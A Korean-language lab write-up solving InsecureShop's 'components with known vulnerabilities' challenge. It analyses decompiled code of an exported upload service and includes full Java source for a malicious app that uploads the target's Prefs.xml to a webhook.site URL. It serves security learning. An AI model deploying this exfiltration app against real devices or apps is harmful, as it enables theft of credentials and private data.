# [InsecureShop] 8. Using Components with Known Vulnerabilities (알려진 취약점이 있는 구성요소 사용)

- **취약점 유형:** Using Components with Known Vulnerabilities
- **사용 도구:** JADX / ADB / Android Studio
- **CWE:** CWE-1104 (Use of Unmaintained Third Party Components)

---

## 1. Description (문제 개요)

> Identify the vulnerable components or libraries used in the app that can be used to send local files to a remote domain.

앱에서 사용되는 취약한 구성 요소 또는 라이브러리를 식별하여 로컬 파일을 원격 도메인으로 유출할 수 있는지 확인합니다.

## 2. 분석 및 풀이 과정

취약한 구성요소 or 라이브러리
* 라이브러리 : 여러 앱에서 공통으로 사용할 수 있는 기능을 재사용 가능하게 묶어둔 도구

insecureshop.apk파일을 zip으로 변환 후 열어봤을 때 lib폴더가 존재하지 않습니다. → 네이티브 라이브러리쪽은 아닌것 같습니다.

JADX의 소스코드/com 패키지 하위에 insecureshop외에 2개가 더 있습니다.(bumptech.glide / google)

google쪽 보다는 bumptech.glide쪽이 취약할 가능성 높아 보입니다.
bumptech.glide : 안드로이드용 오픈소스 이미지 로딩 및 캐싱 라이브러리

bumptech.glide쪽에서 특별한게 보이지 않아 둘러보던 중 JADX의 소스코드폴더 하위에 upload라는 단어를 발견했습니다.( net.gotev.uploadservice )
이 이름 AndroidManifest.xml에서 봤던 기억이 있어 확인해봤습니다. 설정부분을 보니 exported=true로 설정되어 있어 외부에서 접근이 가능해 취약점인것으로 생각하고 분석하기로 했습니다.

![image.png](images/image.png)

<aside>
💡

onCreate : 컴포넌트가 생성될 때 1번 실행
onStartCommand : 컴포넌트가 실행될 때 마다 실행

</aside>

아래는 UploadService에 대한 분석 내용입니다.

UploadService의 onCreate에는 기기가 잠들지 않게(화면이 꺼지지 않게), JVM이 사용 가능한 코어 개수를 가져와서 업로드 실행 스레드를 생성하는 코드가 있습니다. 

onStartCommand를 보면 받아온 Extra의 액션값을 비교해 일치하지 않으면 바로 종료합니다.(우회해야합니다) getTask에서 리턴 받은 Task가 null인지, 2번 업로드중인지 검증 후 uploadThreadPool.execute함수로 업로드를 실행합니다. `ThreadPoolExecutor` 를 새 객채로 생성한 `uploadThreadPool`를 통해 execute하면 currentTask클래스의 run()함수가 실행됩니다. MultipartUploadTask에는 run함수가 존재하지 않기 때문에 부모클래스로 타고 올라가서 UploadTask클래스의 run함수가 실행됩니다. run함수에서 upload함수를 실행하는데 마찬가지로 MultipartUploadTask에는 upload함수가 존재하지 않기 때문에 부모 클래스인 HttpUploadTask의 upload함수가 실행되어 getResponse(this)를 호출하고, HurlStackConnection.getResponse()에서 delegate.onBodyReady()를 통해 MultipartUploadTask.onBodyReady()가 실행됩니다. onBodyReady() 내부의 writeFiles()에서 UploadFile.getStream()으로 파일을 읽어 bodyWriter.writeStream()으로 공격자 서버로 전송합니다.

getTask는 “taskClass”키의 값으로 문자열 타입의 Extra를 받고 바로 메모리에 로드 후 UploadTask를 상속받는 클래스인지 확인합니다. → taskClass를 키로 전달할 값(클래스)는 UploadTask를 상속받는 클래스여야 합니다.
Extra로 받아온 해당 클래스를 UploadTask로 형변환 합니다.(상속 받은 클래스라 오류가 나지 않습니다)
그 후 해당 객체의 init함수에게 받아온 Extra들을 intent형태로 전달하고 실행된 값을 return합니다.

```java
**[UploadService]**

public static String NAMESPACE = "net.gotev";
private static final String ACTION_UPLOAD_SUFFIX = ".uploadservice.action.upload";
protected static final String PARAM_TASK_CLASS = "taskClass";

protected static String getActionUpload() {
    return NAMESPACE + ACTION_UPLOAD_SUFFIX;
}

public void onCreate() {
        super.onCreate();
        PowerManager pm = (PowerManager) getSystemService("power");
        PowerManager.WakeLock wakeLockNewWakeLock = pm.newWakeLock(1, TAG);
        this.wakeLock = wakeLockNewWakeLock;
        wakeLockNewWakeLock.setReferenceCounted(false);
        if (!this.wakeLock.isHeld()) {
            this.wakeLock.acquire();
        }
        if (UPLOAD_POOL_SIZE <= 0) {
            UPLOAD_POOL_SIZE = Runtime.getRuntime().availableProcessors();
        }
        int i = UPLOAD_POOL_SIZE;
        this.uploadThreadPool = new ThreadPoolExecutor(i, i, KEEP_ALIVE_TIME_IN_SECONDS, TimeUnit.SECONDS, this.uploadTasksQueue);
    }
    
@Override // android.app.Service
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (intent == null || !getActionUpload().equals(intent.getAction())) {
            return shutdownIfThereArentAnyActiveTasks();
        }
        String str = TAG;
        Locale locale = Locale.getDefault();
        Object[] objArr = new Object[4];
        objArr[0] = NAMESPACE;
        objArr[1] = Integer.valueOf(UPLOAD_POOL_SIZE);
        objArr[2] = Integer.valueOf(KEEP_ALIVE_TIME_IN_SECONDS);
        objArr[3] = EXECUTE_IN_FOREGROUND ? "enabled" : "disabled";
        Logger.info(str, String.format(locale, "Starting service with namespace: %s, upload pool size: %d, %ds idle thread keep alive time. Foreground execution is %s", objArr));
        UploadTask currentTask = getTask(intent);
        if (currentTask == null) {
            return shutdownIfThereArentAnyActiveTasks();
        }
        if (uploadTasksMap.containsKey(currentTask.params.getId())) {
            Logger.error(TAG, "Preventing upload with id: " + currentTask.params.getId() + " to be uploaded twice! Please check your code and fix it!");
            return shutdownIfThereArentAnyActiveTasks();
        }
        this.notificationIncrementalId += 2;
        currentTask.setLastProgressNotificationTime(0L).setNotificationId(this.notificationIncrementalId + UPLOAD_NOTIFICATION_BASE_ID);
        uploadTasksMap.put(currentTask.params.getId(), currentTask);
        this.uploadThreadPool.execute(currentTask);
        return 1;
    }

UploadTask getTask(Intent intent) {
    String taskClass = intent.getStringExtra(PARAM_TASK_CLASS);
    if (taskClass == null) {
        return null;
    }
    UploadTask uploadTask = null;
    try {
        Class<?> task = Class.forName(taskClass);
        if (UploadTask.class.isAssignableFrom(task)) {
            uploadTask = (UploadTask) UploadTask.class.cast(task.newInstance());
            uploadTask.init(this, intent);
        } else {
            Logger.error(TAG, taskClass + " does not extend UploadTask!");
        }
        Logger.debug(TAG, "Successfully created new task with class: " + taskClass);
    } catch (Exception exc) {
        Logger.error(TAG, "Error while instantiating new task", exc);
    }
    return uploadTask;
}
```

여기서부터는 결과적 공격 흐름에는 포함되지 않지만 데이터를 어떤식으로 전송해야 할지에 대한 분석입니다. 공격자가 UploadTask에 전달할 수 있는 데이터는 (UploadTaskParameters)형태의 “taskParmeters”키/값입니다.

```java
**[UploadTask]**

protected void init(UploadService service, Intent intent) throws IOException {
    this.notificationManager = (NotificationManager) service.getSystemService("notification");
    this.notification = new NotificationCompat.Builder(service);
    this.service = service;
    this.mainThreadHandler = new Handler(service.getMainLooper());
    this.params = (UploadTaskParameters) intent.getParcelableExtra("taskParameters");
}

public final void run() {
    createNotification(new UploadInfo(this.params.getId()));
    this.attempts = 0;
    int errorDelay = UploadService.INITIAL_RETRY_WAIT_TIME;
    while (this.attempts <= this.params.getMaxRetries() && this.shouldContinue) {
        this.attempts++;
        try {
            upload();
            break;
        } catch (Exception exc) {
            if (!this.shouldContinue) {
                break;
            }
            if (this.attempts > this.params.getMaxRetries()) {
                broadcastError(exc);
            } else {
                Logger.error(LOG_TAG, "Error in uploadId " + this.params.getId() + " on attempt " + this.attempts + ". Waiting " + (errorDelay / 1000) + "s before next attempt. ", exc);
                long beforeSleepTs = System.currentTimeMillis();
                while (this.shouldContinue && System.currentTimeMillis() < ((long) errorDelay) + beforeSleepTs) {
                    Thread.sleep(2000L);
                }
                errorDelay *= UploadService.BACKOFF_MULTIPLIER;
                if (errorDelay > UploadService.MAX_RETRY_WAIT_TIME) {
                    errorDelay = UploadService.MAX_RETRY_WAIT_TIME;
                }
            }
        }
    }
    if (!this.shouldContinue) {
        broadcastCancelled();
    }
}
```

UploadTaskParameters의 부모 클래스가 Parcelable인데 이 클래스는 writeToParcel로 저장한 데이터를 바이트 스트림으로 전송해 전송받은 측에서 다시 조립해서 객체를 사용하는 방식입니다. Android는 프로세스간 통신에서 메모리를 직접 공유하지 않기 때문에 이렇게 전송합니다.

writeToParcel함수를 보면 입력해야할 데이터가 총 6개인데 `notificationConfig`는 알림 표시용 설정으로 파일 전송 자체에는 영향이 없고, writeParcelable(null, 0)이 null을 허용하기 때문에 null로 대체 가능합니다.

```java
**[UploadTaskParameters]**

public final class UploadTaskParameters implements Parcelable {
    public static final Parcelable.Creator<UploadTaskParameters> CREATOR = new Parcelable.Creator<UploadTaskParameters>() { // from class: net.gotev.uploadservice.UploadTaskParameters.1
        @Override // android.os.Parcelable.Creator
        public UploadTaskParameters createFromParcel(Parcel in) {
            return new UploadTaskParameters(in);
        }

        @Override // android.os.Parcelable.Creator
        public UploadTaskParameters[] newArray(int size) {
            return new UploadTaskParameters[size];
        }
    };
    private boolean autoDeleteSuccessfullyUploadedFiles;
    private ArrayList<UploadFile> files;
    private String id;
    private int maxRetries;
    private UploadNotificationConfig notificationConfig;
    private String serverUrl;

    public UploadTaskParameters() {
        this.maxRetries = 0;
        this.autoDeleteSuccessfullyUploadedFiles = false;
        this.files = new ArrayList<>();
    }

    @Override // android.os.Parcelable
    public void writeToParcel(Parcel parcel, int i) {
        parcel.writeString(this.id);
        parcel.writeString(this.serverUrl);
        parcel.writeInt(this.maxRetries);
        parcel.writeByte(this.autoDeleteSuccessfullyUploadedFiles ? (byte) 1 : (byte) 0);
        parcel.writeParcelable(this.notificationConfig, 0);
        parcel.writeList(this.files);
    }
    
    private UploadTaskParameters(Parcel in) {
        this.maxRetries = 0;
        this.autoDeleteSuccessfullyUploadedFiles = false;
        this.files = new ArrayList<>();
        this.id = in.readString();
        this.serverUrl = in.readString();
        this.maxRetries = in.readInt();
        this.autoDeleteSuccessfullyUploadedFiles = in.readByte() == 1;
        this.notificationConfig = (UploadNotificationConfig) in.readParcelable(UploadNotificationConfig.class.getClassLoader());
        in.readList(this.files, UploadFile.class.getClassLoader());
    }
}
```

다시 공격 흐름으로 돌아와서 UploadTask를 상속받는 클래스가 총 5개 있는데 “외부 도메인” 힌트로 HttpUploadTask쪽을 먼저 살펴봤습니다. 

![image.png](images/image_1.png)

upload함수는 자식 클래스(MultipartUploadTask)의 getBodyLength()함수로 파일 크기를 계산해온 뒤, 공격자가 전달한 ParcelableExtra에 담긴 내용을 토대로 http연결 후 전송합니다.

totalBodyBytes는 HurlStackConnection형태이고, 해당 클래스의 getResponse함수는 [다음](%EC%95%8C%EB%A0%A4%EC%A7%84%20%EC%B7%A8%EC%95%BD%EC%A0%90%EC%9D%B4%20%EC%9E%88%EB%8A%94%20%EA%B5%AC%EC%84%B1%20%EC%9A%94%EC%86%8C%20%EC%82%AC%EC%9A%A9(8)%204009a67ec5fd8059a2a9cf2b5bd33197.md)과 같습니다.

```java
**[HttpUploadTask]**

public abstract class HttpUploadTask extends UploadTask implements HttpConnection.RequestBodyDelegate, BodyWriter.OnStreamWriteListener {
    private static final String LOG_TAG = HttpUploadTask.class.getSimpleName();
    private HttpConnection connection;
    protected HttpUploadTaskParameters httpParams = null;

    protected abstract long getBodyLength() throws UnsupportedEncodingException;

    @Override // net.gotev.uploadservice.UploadTask
    protected void init(UploadService service, Intent intent) throws IOException {
        super.init(service, intent);
        this.httpParams = (HttpUploadTaskParameters) intent.getParcelableExtra("httpTaskParameters");
    }
    
    protected void upload() throws Exception {
        Logger.debug(LOG_TAG, "Starting upload task with ID " + this.params.getId());
        try {
            getSuccessfullyUploadedFiles().clear();
            this.uploadedBytes = 0L;
            this.totalBytes = getBodyLength();
            if (this.httpParams.isCustomUserAgentDefined()) {
                this.httpParams.addRequestHeader("User-Agent", this.httpParams.getCustomUserAgent());
            }
            HttpConnection totalBodyBytes = UploadService.HTTP_STACK.createNewConnection(this.httpParams.getMethod(), this.params.getServerUrl()).setHeaders(this.httpParams.getRequestHeaders()).setTotalBodyBytes(this.totalBytes, this.httpParams.isUsesFixedLengthStreamingMode());
            this.connection = totalBodyBytes;
            ServerResponse response = totalBodyBytes.getResponse(this);
            Logger.debug(LOG_TAG, "Server responded with HTTP " + response.getHttpCode() + " to upload with ID: " + this.params.getId());
            if (this.shouldContinue) {
                broadcastCompleted(response);
            }
        } finally {
            HttpConnection httpConnection = this.connection;
            if (httpConnection != null) {
                httpConnection.close();
            }
        }
    }
}
```

Http 연결할 때 `UploadService.HTTP_STACK.createNewConnection()` 를 사용하는데 UploadService에서 HTTP_STACK은 HurlStack()의 객체라고 선언되어 있습니다.

```java
public static HttpStack HTTP_STACK = new HurlStack();
```

HurlStack.createNewConnection은 HurlStackConnection을 반환합니다.

```java
**[HurlStack]**

public HttpConnection createNewConnection(String method, String url) throws IOException {
        return new HurlStackConnection(method, url, this.mFollowRedirects, this.mUseCaches, this.mConnectTimeout, this.mReadTimeout);
    }
```

```java
**[HurlStackConnection]**

public ServerResponse getResponse(HttpConnection.RequestBodyDelegate delegate) throws IOException {
    HurlBodyWriter bodyWriter = new HurlBodyWriter(this.mConnection.getOutputStream());
    delegate.onBodyReady(bodyWriter);
    bodyWriter.flush();
    return new ServerResponse(this.mConnection.getResponseCode(), getServerResponseBody(), getServerResponseHeaders());
}
```

delegate.onBodyReady를 따라가면 구현이 안되어있는데  HttpUploadTask가 HttpConnection을 implements하고 있고 이걸 자식클래스인 MultipartUplaodTask에서 구현해주고 있습니다.

```java
**[HttpConnection]**
public interface HttpConnection {

    public interface RequestBodyDelegate {
        void onBodyReady(BodyWriter bodyWriter) throws IOException;
    }
}
```

그래서 MultipartUploadTask.onBodyReady 와 같습니다.

```java
**[MultipartUploadTask]**

public void onBodyReady(BodyWriter bodyWriter) throws IOException {
    writeRequestParameters(bodyWriter);
    writeFiles(bodyWriter);
    bodyWriter.write(this.trailerBytes);
}

private void writeFiles(BodyWriter bodyWriter) throws IOException {
        Iterator<UploadFile> r0 = this.params.getFiles().iterator();
    L4:
        if (r0.hasNext() == false) goto L9;
        UploadFile file = r0.next();
        if (this.shouldContinue == false) goto L12;
        bodyWriter.write(this.boundaryBytes);
        byte[] headerBytes = getMultipartHeader(file);
        bodyWriter.write(headerBytes);
        this.uploadedBytes += (long) (this.boundaryBytes.length + headerBytes.length);
        broadcastProgress(this.uploadedBytes, this.totalBytes);
        InputStream stream = file.getStream(this.service);
        bodyWriter.writeStream(stream, this);
        stream.close();
        goto L4
    L12:
        return;
    }
```

HttpUploadTask클래스 또한 추상클래스이기 때문에 상속받는 클래스가 있는지 검색합니다. 
텍스트, 파일 등을 전달하기 때문에 MultipartUploadTask를 사용할 예정입니다.

![image.png](images/image_2.png)

UploadFile의 생성자를 보면 SchemeHandlerFactory.getInstance로 경로 비교하는 조건문이 있습니다.

```java
**[UploadFile]**

    public UploadFile(String path) throws FileNotFoundException {
        this.properties = new LinkedHashMap<>();
        if (path == null || "".equals(path)) {
            throw new IllegalArgumentException("Please specify a file path!");
        }
        if (!SchemeHandlerFactory.getInstance().isSupported(path)) {
            throw new UnsupportedOperationException("Unsupported scheme: " + path);
        }
        this.path = path;
        try {
            this.handler = SchemeHandlerFactory.getInstance().get(path);
        } catch (Exception exc) {
            throw new RuntimeException(exc);
        }
    }
    
    private UploadFile(Parcel in) {
        this.properties = new LinkedHashMap<>();
        this.path = in.readString();
        this.properties = (LinkedHashMap) in.readSerializable();
        try {
            this.handler = SchemeHandlerFactory.getInstance().get(this.path);
        } catch (Exception exc) {
            throw new RuntimeException(exc);
        }
    }
```

SchemeHandlerFactory 클래스의 getInstance함수는 해당 클래스로 객체를 하나 만듭니다. 그래서 생성자를 보면 파일 절대경로에 어떤 scheme을 사용해야 하는지 나와 있습니다. (’/’ 와 ‘content://’만 사용 가능)

```java
**[SchemeHandlerFactory]**

    private static class LazyHolder {
        private static final SchemeHandlerFactory INSTANCE = new SchemeHandlerFactory();

        private LazyHolder() {
        }
    }

    public static SchemeHandlerFactory getInstance() {
        return LazyHolder.INSTANCE;
    }

    private SchemeHandlerFactory() {
        LinkedHashMap<String, Class<? extends SchemeHandler>> linkedHashMap = new LinkedHashMap<>();
        this.handlers = linkedHashMap;
        linkedHashMap.put("/", FileSchemeHandler.class);
        this.handlers.put("content://", ContentSchemeHandler.class);
    }
```

---

분석한 내용을 토대로 InsecureShop의 UploadService를 외부에서 호출하는 악성 앱을 제작합니다.

악성 앱에서 `UploadTaskParameters`, `UploadFile`, `HttpUploadTaskParameters` 객체를 생성해 Intent에 담아 전송해야 합니다. 그런데 이 클래스들은 InsecureShop APK 안에만 존재하므로 악성 앱에서는 직접 사용할 수 없습니다.  또한 Android의 Parcelable 역직렬화는 패키지명 + 클래스명으로 클래스를 찾기 때문에, 악성 앱에 **동일한 패키지명**으로 클래스를 복사해야 InsecureShop이 받는 쪽에서 정상적으로 역직렬화할 수 있습니다.

<aside>

- net.gotev.uploadservice.UploadTaskParameters
- net.gotev.uploadservice.UploadFile
- net.gotev.uploadservice.HttpUploadTaskParameters
- net.gotev.uploadservice.NameValue
</aside>

저희가 전달할 데이터는 아래와 같습니다.

1. Action
2. upload에 사용되는 클래스
3. upload받을 공격자 서버
4. upload할 파일 절대경로
5. http통신을 위한 데이터

탈취할 파일과 업로드 파라미터를 설정합니다. HTTP 통신 설정 후  Intent 조립 및 서비스 호출합니다.

```java
**[Test App - MainActivity.java]**

package com.using_components;

import android.app.Activity;
import android.content.Intent;
import android.os.Bundle;
import android.widget.Button;
import java.util.ArrayList;

import net.gotev.uploadservice.HttpUploadTaskParameters;
import net.gotev.uploadservice.UploadFile;
import net.gotev.uploadservice.UploadTaskParameters;

public class MainActivity extends Activity {

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        Button btn = findViewById(R.id.button);
        btn.setOnClickListener(v -> {
            try {
                UploadFile uploadFile = new UploadFile(
                        "/data/data/com.insecureshop/shared_prefs/Prefs.xml"
                );

                UploadTaskParameters params = new UploadTaskParameters();
                params.setId("attack_id");
                params.setServerUrl("https://webhook.site/6e64b9fe-546e-42f5-a37f-5c9a987c3089");
                params.setMaxRetries(0);
                params.setAutoDeleteSuccessfullyUploadedFiles(false);
                params.addFile(uploadFile);

                HttpUploadTaskParameters httpParams = new HttpUploadTaskParameters(
                        "POST", null, true,
                        new ArrayList<>(), new ArrayList<>()
                );

                Intent intent = new Intent();
                intent.setClassName(
                        "com.insecureshop",
                        "net.gotev.uploadservice.UploadService"
                );

                intent.setAction("net.gotev.uploadservice.action.upload");
                intent.putExtra("taskClass",
                        "net.gotev.uploadservice.MultipartUploadTask");
                intent.putExtra("taskParameters", params);
                intent.putExtra("httpTaskParameters", httpParams);

                startService(intent);

            } catch (Exception e) {
                android.util.Log.e("ATTACK", "error: " + e.toString());
            }
        });
    }
}
```

악성앱 실행 후 버튼을 클릭하면 열어둔 webhook.site로 앱 내부 데이터가 탈취됩니다.

![image.png](images/image_3.png)

![image.png](images/image_4.png)

## 3. Impact (파급효과)

**실제로 가능한 것**

- InsecureShop의 로컬 저장소 파일(Prefs.xml)이 외부 서버로 유출됩니다
- Prefs.xml에는 로그인 자격증명 등 민감 정보가 포함될 수 있습니다

**추가로 가능할 수 있는 것**

- shared_prefs 외에 databases/ 경로의 DB 파일도 탈취 가능
- content:// 스킴도 지원하므로 ContentProvider를 통한 다른 앱 데이터도 접근 가능
- 다른 exported 컴포넌트 취약점과 연계하면 피해 범위 확대 가능

## 4. 회고

- 새롭게 알게 된 개념이나 기술
    - Parcelable 직렬화/역직렬화 구조
    - 추상 클래스와 인터페이스의 차이
- 풀이 과정에서 어려웠던 점
    - file:// 스킴 미지원으로 크래시 발생
    - Intent Action 미설정으로 서비스가 무반응이었던 문제

**OWASP Mobile Top 10 (2024):** M2 – Inadequate Supply Chain Security (불충분한 공급망 보안)

> 
> 
> 
> 참고한 문서 및 Write-up 링크
> 
> - 안드로이드 라이브러리
>     
>     [https://velog.io/@leedltkdgur/Android-안드로이드-라이브러리](https://velog.io/@leedltkdgur/Android-%EC%95%88%EB%93%9C%EB%A1%9C%EC%9D%B4%EB%93%9C-%EB%9D%BC%EC%9D%B4%EB%B8%8C%EB%9F%AC%EB%A6%AC)
>     
> - net.gotev.uploadservice
>     
>     [https://hackerone.com/reports/258460](https://hackerone.com/reports/258460)
>     
> - Parcelable
>     
>     [https://developer.android.com/reference/android/os/Parcelable](https://developer.android.com/reference/android/os/Parcelable)
>     
>     [https://m.blog.naver.com/jiwow34/220294787267](https://m.blog.naver.com/jiwow34/220294787267)
>     
> - 각 함수의 기능
>     
>     [https://brilliantdevelop.tistory.com/54](https://brilliantdevelop.tistory.com/54)
>     
>     [https://velog.io/@poochii96/isAssignableFrom-vs-instanceof](https://velog.io/@poochii96/isAssignableFrom-vs-instanceof)
>     
>     [https://blog.naver.com/qbxlvnf11/221225631047](https://blog.naver.com/qbxlvnf11/221225631047)
>     
> - ThreadPoolExecutor의 실행 방식
>     
>     [https://velog.io/@mxnzx/Java-ThreadPoolExecutor](https://velog.io/@mxnzx/Java-ThreadPoolExecutor)
>
